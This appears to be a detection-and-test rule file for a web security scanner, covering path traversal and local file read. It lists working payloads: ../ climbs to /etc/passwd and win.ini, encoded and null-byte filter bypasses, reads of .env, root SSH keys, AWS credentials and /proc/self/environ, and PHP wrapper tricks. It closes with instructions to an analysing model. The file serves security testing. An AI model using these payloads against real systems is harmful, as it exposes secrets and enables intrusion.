---
id: path-traversal
name: Path Traversal / Local File Read
version: 1
owasp: ["WSTG-ATHZ-01", "API1:2023"]
match:
  any:
    # Names that carry a file or path. Not name, content, page or view: those are ordinary
    # fields (and pagination) far more often than file paths.
    - request.param_matches: '(?i)^(file|filename|file_?name|filepath|file_?path|path|dir|directory|folder|doc|document|template|include|inc|load|read|download|attachment|report|log|logfile)$'
    - request.json_path_matches: '(?i)(^|\.)(file|filename|filePath|path|template|document|attachment|resource)$'
    - request.path_matches: '(?i)/(download|export|render|preview|attachment|getfile|readfile|viewfile|fetchfile)(/|$)'
references:
  - https://portswigger.net/web-security/file-path-traversal
checklist:
  - id: basic-traversal
    title: Read a file outside the intended directory
    impact: 5
    effort: 1
    likelihood: 0.35
    where: "the parameter that names a file or path"
    expect: "Contents of a file other than the one requested - lines of /etc/passwd or win.ini."
    payloads:
      - {name: unix, value: "../../../../../../etc/passwd"}
      - {name: unix absolute, value: "/etc/passwd"}
      - {name: windows, value: "..\\..\\..\\..\\windows\\win.ini"}
      - {name: windows absolute, value: "C:\\windows\\win.ini"}
  - id: traversal-filter-bypass
    title: Defeat the traversal filter
    rationale: Most filters strip one pass of ../ or decode once. Both are trivially defeated
      and both are extremely common.
    impact: 5
    effort: 1
    likelihood: 0.35
    where: "the parameter that names a file or path"
    expect: "The encoded or doubled sequence gets through where plain ../ was blocked."
    payloads:
      - {name: doubled sequence, value: "....//....//....//etc/passwd"}
      - {name: url encoded, value: "..%2f..%2f..%2fetc%2fpasswd"}
      - {name: double encoded, value: "..%252f..%252f..%252fetc%252fpasswd"}
      - {name: utf8 overlong, value: "..%c0%af..%c0%afetc%c0%afpasswd"}
      - {name: backslash variant, value: "..%5c..%5c..%5cwindows%5cwin.ini"}
      - {name: leading slash strip, value: "/../../../etc/passwd"}
  - id: expected-prefix
    title: Start inside the expected directory, then climb out
    rationale: Defeats a check that requires the path to begin with the intended folder.
    impact: 5
    effort: 1
    likelihood: 0.3
    where: "the parameter that names a file or path"
    expect: "The outside file is returned once the path starts with the expected folder."
    payloads:
      - {name: prefix then climb, value: "/var/www/images/../../../etc/passwd"}
  - id: required-extension
    title: Satisfy a required extension
    rationale: Defeats a check that requires the path to end with .png or similar.
    impact: 5
    effort: 2
    likelihood: 0.3
    where: "the parameter that names a file or path"
    expect: "The file is returned despite the required extension - it was truncated or ignored."
    payloads:
      - {name: null byte, value: "../../../../etc/passwd%00.png"}
      - {name: question truncation, value: "../../../../etc/passwd?.png"}
      - {name: semicolon, value: "../../../../etc/passwd;.png"}
  - id: high-value-targets
    title: Read the files that actually matter
    rationale: /etc/passwd proves the bug. Configuration and key material is the impact.
    impact: 5
    effort: 1
    likelihood: 0.4
    where: "the parameter that names a file or path"
    expect: "Configuration, keys or source code in the response."
    payloads:
      - {name: app config, value: "../../.env"}
      - {name: source, value: "../../config/database.yml"}
      - {name: ssh key, value: "../../../../root/.ssh/id_rsa"}
      - {name: proc self, value: "/proc/self/environ"}
      - {name: proc cmdline, value: "/proc/self/cmdline"}
      - {name: aws creds, value: "../../../../root/.aws/credentials"}
      - {name: java webapp, value: "../../WEB-INF/web.xml"}
  - id: wrapper-abuse
    title: PHP wrappers and stream handlers
    impact: 5
    effort: 2
    likelihood: 0.2
    where: "the parameter that names a file or path"
    expect: "Base64-encoded source, or another wrapper's output, in the response."
    payloads:
      - {name: base64 source read, value: "php://filter/convert.base64-encode/resource=index.php"}
      - {name: data wrapper, value: "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg=="}
---

You are analysing an endpoint that takes a **file-shaped parameter**.

This parameter naming pattern over-reports badly, so establish the basics first:

1. **Does the value reach the filesystem?** Evidence for: the response body changes with the
   value, a 404 that differs from a 400, an error naming a path. Evidence against: the value
   is only ever an opaque id, or the response is identical for every value.
2. **What does a rejection look like?** Compare a valid value against `../`. If both return
   the same page, there may be no filesystem access at all. If the traversal attempt returns
   a distinct error, a filter exists and the bypasses are the interesting payloads.
3. **Is the extension constrained?** If every observed value ends in the same extension, the
   handler probably appends or requires it, which changes which payloads can work.

Name the exact parameter and quote an observed value. If the only evidence is the parameter's
name, say the finding is speculative.
